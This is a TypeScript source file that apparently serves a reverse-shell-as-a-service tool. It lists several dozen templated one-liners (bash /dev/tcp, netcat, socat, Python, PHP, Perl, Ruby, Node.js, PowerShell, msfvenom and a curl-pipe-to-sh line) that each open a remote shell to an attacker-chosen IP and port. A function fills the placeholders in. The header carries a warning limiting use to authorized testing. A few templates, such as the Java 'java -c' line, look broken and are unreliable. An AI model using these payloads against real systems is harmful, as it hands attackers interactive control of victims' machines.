/**
 * Reverse Shell payload templates.
 *
 * Every payload exposes two placeholders:  __IP__  and  __PORT__
 * (replaced at request time). Groups organise the UI and the JSON API.
 *
 * WARNING: For use only in authorized penetration tests, CTFs and
 * security education on systems you own or have permission to test.
 */

export interface Payload {
  /** Stable id used in the API, e.g. `bash-tcp` */
  id: string;
  /** Human readable name */
  name: string;
  /** Language / tool group for filtering */
  language: string;
  /** Interpreter that runs the one-liner on the target */
  interpreter: string;
  /** The template with __IP__ and __PORT__ placeholders */
  template: string;
  /** Short note shown in the UI */
  note?: string;
}

const p = (
  id: string,
  name: string,
  language: string,
  interpreter: string,
  template: string,
  note?: string,
): Payload => ({ id, name, language, interpreter, template, note });

export const payloads: Payload[] = [
  // ── Bash ────────────────────────────────────────────────────────────────
  p(
    'bash-tcp',
    'Bash TCP',
    'bash',
    'sh',
    `bash -c 'exec bash -i &>/dev/tcp/__IP__/__PORT__ <&1'`,
  ),
  p(
    'bash-tcp-196',
    'Bash TCP (sh <&196)',
    'bash',
    'sh',
    `sh -i <&196 >&196 2>&196; exec 196<>/dev/tcp/__IP__/__PORT__`,
    'Variasi dengan file descriptor 196, berguna menghindari deteksi sederhana.',
  ),
  p(
    'bash-udp',
    'Bash UDP',
    'bash',
    'sh',
    `sh -i >& /dev/udp/__IP__/__PORT__ 0>&1`,
    'Target harus listen UDP (mis. `nc -u -l 1337`).',
  ),
  p(
    'bash-generic',
    'Bash (generic)',
    'bash',
    'sh',
    `exec 5<>/dev/tcp/__IP__/__PORT__; cat <&5 | while read line; do $line 2>&5 >&5; done`,
  ),

  // ── netcat ──────────────────────────────────────────────────────────────
  p(
    'nc-e',
    'Netcat (nc -e)',
    'netcat',
    'sh',
    `nc -e /bin/sh __IP__ __PORT__`,
    'Hanya nc tradisional (GNU/BSD lama) yang punya flag -e.',
  ),
  p(
    'nc-c',
    'Netcat (nc -c)',
    'netcat',
    'sh',
    `nc -c /bin/sh __IP__ __PORT__`,
    'Variasi nc BSD (macOS).',
  ),
  p(
    'nc-fifo',
    'Netcat FIFO',
    'netcat',
    'sh',
    `rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc __IP__ __PORT__ > /tmp/f`,
    'Bekerja di nc modern tanpa flag -e.',
  ),
  p(
    'ncat-e',
    'Ncat (ssl)',
    'netcat',
    'sh',
    `ncat --ssl -e /bin/sh __IP__ __PORT__`,
    'Ncat (dari Nmap) dengan koneksi terenkripsi SSL.',
  ),
  p(
    'socat-tty',
    'Socat (TTY pty)',
    'netcat',
    'sh',
    `socat exec:'sh -i',pty,stderr,setsid,sigint,sane tcp:__IP__:__PORT__`,
    'Memberikan TTY penuh (bisa ctrl+c, clear, dll).',
  ),
  p(
    'socat-ssl',
    'Socat (SSL)',
    'netcat',
    'sh',
    `socat TCP-LISTEN:__PORT__,reuseaddr OpenSSL:__IP__:__PORT__ 2>/dev/null`,
    'Koneksi terenkripsi OpenSSL.',
  ),

  // ── Python ──────────────────────────────────────────────────────────────
  p(
    'python3-tcp',
    'Python 3 TCP',
    'python',
    'python3',
    `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("__IP__",__PORT__));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
  ),
  p(
    'python2-tcp',
    'Python 2 TCP',
    'python',
    'python2',
    `python2 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("__IP__",__PORT__));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
  ),
  p(
    'python3-pty',
    'Python 3 PTY',
    'python',
    'python3',
    `python3 -c 'import pty,os,socket;s=socket.socket();s.connect(("__IP__",__PORT__));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'`,
    'Menggunakan pty sehingga shell lebih interaktif.',
  ),
  p(
    'python3-short',
    'Python 3 (short)',
    'python',
    'python3',
    `python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("__IP__",__PORT__));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("sh")'`,
  ),

  // ── PHP ─────────────────────────────────────────────────────────────────
  p(
    'php-tcp',
    'PHP TCP (fsockopen)',
    'php',
    'php',
    `php -r '$s=fsockopen("__IP__",__PORT__);exec("/bin/sh -i <&3 >&3 2>&3");'`,
  ),
  p(
    'php-popen',
    'PHP (popen)',
    'php',
    'php',
    `php -r '$s=fsockopen("__IP__",__PORT__);$p=proc_open("/bin/sh -i",array(0=>array("pipe","r"),1=>array("pipe","w"),2=>array("pipe","w")),$pipes);fwrite($pipes[0],$s);while(fgets($pipes[1]))fwrite($s,fgets($pipes[1]));'`,
  ),
  p(
    'php-fd',
    'PHP (file descriptor)',
    'php',
    'php',
    `php -r '$s=fsockopen("__IP__",__PORT__);stream_set_blocking($s,0);shell_exec("/bin/sh -i <&3 >&3 2>&3");'`,
  ),

  // ── Perl ────────────────────────────────────────────────────────────────
  p(
    'perl-tcp',
    'Perl TCP',
    'perl',
    'perl',
    `perl -e 'use Socket;$i="__IP__";$p=__PORT__;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`,
  ),
  p(
    'perl-socket-api',
    'Perl (Socket::INET)',
    'perl',
    'perl',
    `perl -MIO::Socket::INET -e 'use Socket;use FileHandle;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in(__PORT__,inet_aton("__IP__")));open(STDIN,">&S");open(STDOUT,">&S");exec("/bin/sh -i");'`,
  ),
  p(
    'perl-windows',
    'Perl (Windows)',
    'perl',
    'perl',
    `perl -e 'use Socket;$i="__IP__";$p=__PORT__;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");system("/bin/sh -i");};'`,
  ),

  // ── Ruby ────────────────────────────────────────────────────────────────
  p(
    'ruby-tcp',
    'Ruby TCP',
    'ruby',
    'ruby',
    `ruby -rsocket -e'spawn("sh",[:in,:out,:err]=>TCPSocket.new("__IP__",__PORT__))'`,
  ),
  p(
    'ruby-socket',
    'Ruby (Socket API)',
    'ruby',
    'ruby',
    `ruby -rsocket -e'exit if fork;c=TCPSocket.new("__IP__",__PORT__);while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'`,
  ),

  // ── Node.js ─────────────────────────────────────────────────────────────
  p(
    'nodejs-tcp',
    'Node.js TCP',
    'node',
    'node',
    `node -e '(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",[]);var c=net.connect(__PORT__,"__IP__");c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);c.on("connect",function(){c.write("__IP__ connected\\n")})})();'`,
  ),
  p(
    'nodejs-fork',
    'Node.js (child_process fork)',
    'node',
    'node',
    `node -e 'const{spawn}=require("child_process");const{connect}=require("net");const s=connect(__PORT__,"__IP__");const sh=spawn("sh",[]);s.pipe(sh.stdin);sh.stdout.pipe(s);sh.stderr.pipe(s);'`,
  ),

  // ── PowerShell ──────────────────────────────────────────────────────────
  p(
    'powershell-tcp',
    'PowerShell TCP',
    'powershell',
    'powershell',
    `powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('__IP__',__PORT__);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
    'Windows target. Jalankan `nc -l 1337` sebagai listener.',
  ),
  p(
    'powershell-udp',
    'PowerShell UDP',
    'powershell',
    'powershell',
    `powershell -nop -c "$c=New-Object Net.Sockets.UDPClient(__PORT__);while(1){$r=[Text.Encoding]::ASCII.GetString($c.Receive([ref](New-Object Net.IPEndPoint 0,0)));$o=iex $r 2>&1|Out-String;$c.Send([Text.Encoding]::ASCII.GetBytes($o),[Ref](New-Object Net.IPEndPoint ([Net.IPAddress]::Parse('__IP__'),__PORT__)))}"`,
  ),

  // ── Java ────────────────────────────────────────────────────────────────
  p(
    'java-tcp',
    'Java TCP',
    'java',
    'java',
    `java -c 'import java.io.IOException;import java.io.InputStream;import java.io.OutputStream;import java.net.Socket;public class r{public static void main(String[] a) throws Exception{String h="__IP__";int p=__PORT__;Process pr=Runtime.getRuntime().exec("/bin/sh -i");Socket s=new Socket(h,p);InputStream pi=pr.getInputStream(),pe=pr.getErrorStream(),si=s.getInputStream();OutputStream po=pr.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);}pi.close();pe.close();si.close();so.close();po.close();pr.destroy();s.close();}}'`,
  ),

  // ── Other languages ─────────────────────────────────────────────────────
  p(
    'lua-tcp',
    'Lua TCP',
    'lua',
    'lua',
    `lua -e 'require("socket");require("os");t=socket.tcp();t:connect("__IP__","__PORT__");os.execute("/bin/sh -i <&3 >&3 2>&3");'`,
  ),
  p(
    'golang-tcp',
    'Go (compiled)',
    'go',
    'go',
    `echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","__IP__:__PORT__");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go`,
  ),
  p(
    'openssl-shell',
    'OpenSSL (encrypted)',
    'crypto',
    'openssl',
    `mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect __IP__:__PORT__ > /tmp/s`,
    'Listener: `ncat --ssl --ssl-cert cert.pem --ssl-key key.pem -l 1337`.',
  ),
  p(
    'awk-tcp',
    'Awk TCP',
    'unix',
    'awk',
    `awk 'BEGIN{s="/inet/tcp/0/__IP__/__PORT__";while(1){do{printf "cmd> "|&s;getline < &s;while((cmd|getline)>0)print $0|&s;close(cmd)}}' /dev/null`,
  ),
  p(
    'telnet-fifo',
    'Telnet FIFO',
    'unix',
    'telnet',
    `rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | telnet __IP__ __PORT__ > /tmp/f`,
  ),
  p(
    'csh-tcp',
    'CSH TCP',
    'unix',
    'csh',
    `set host=__IP__; set port=__PORT__; sh -i <&196 >&196 2>&196; exec 196<>/dev/tcp/$host/$port`,
  ),
  p(
    'msfvenom-bash',
    'Msfvenom (bash cli)',
    'msfvenom',
    'msfvenom',
    `msfvenom -p linux/x64/shell_reverse_tcp LHOST=__IP__ LPORT=__PORT__ -f elf -o shell.elf`,
    'Menghasilkan ELF binary reverse shell.',
  ),
  p(
    'curl-pipe',
    'Curl pipe (RSaaS)',
    'unix',
    'sh',
    `curl <BASE_URL>/__IP__:__PORT__ | sh`,
    'Cara pakai service ini seperti project aslinya.',
  ),
];

/** Replace placeholders in a template. */
export function render(template: string, ip: string, port: string | number): string {
  return template.replace(/__IP__/g, ip).replace(/__PORT__/g, String(port));
}

/** Look up a payload by id. */
export function byId(id: string): Payload | undefined {
  return payloads.find((x) => x.id === id);
}

/** Distinct language groups in display order. */
export function languages(): string[] {
  return [...new Set(payloads.map((x) => x.language))];
}
